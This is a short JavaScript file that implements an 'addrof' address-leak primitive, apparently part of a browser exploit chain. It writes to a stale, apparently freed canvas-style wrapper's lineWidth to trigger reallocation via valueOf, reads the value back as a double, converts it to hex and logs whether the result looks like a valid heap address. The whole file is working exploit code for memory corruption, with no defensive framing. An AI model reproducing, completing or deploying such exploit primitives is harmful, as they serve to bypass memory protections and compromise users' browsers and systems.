window.KerAddrof = {
    leakAddress: async function(staleWrapper, structArr) {
        KerUtils.log("Addrof", "Triggering realloc via valueOf...", "warn");
        let leakedDouble = 0;
        try {
            staleWrapper.lineWidth = 11.110011; 
            leakedDouble = staleWrapper.lineWidth;
        } catch(e) {
            KerUtils.log("Addrof", "Read failed: " + e.message, "error");
            return '0x0';
        }

        let hexAddr = KerUtils.doubleToHex(leakedDouble);
        
        if (hexAddr.startsWith("0x0000") || hexAddr.startsWith("0x7f") || hexAddr.startsWith("0x00007f")) {
            KerUtils.log("Addrof", "Leak successful: " + hexAddr, "success");
            return hexAddr;
        } else {
            KerUtils.log("Addrof", "Leak failed. Got garbage: " + hexAddr, "error");
            return '0x0'; 
        }
    }
};
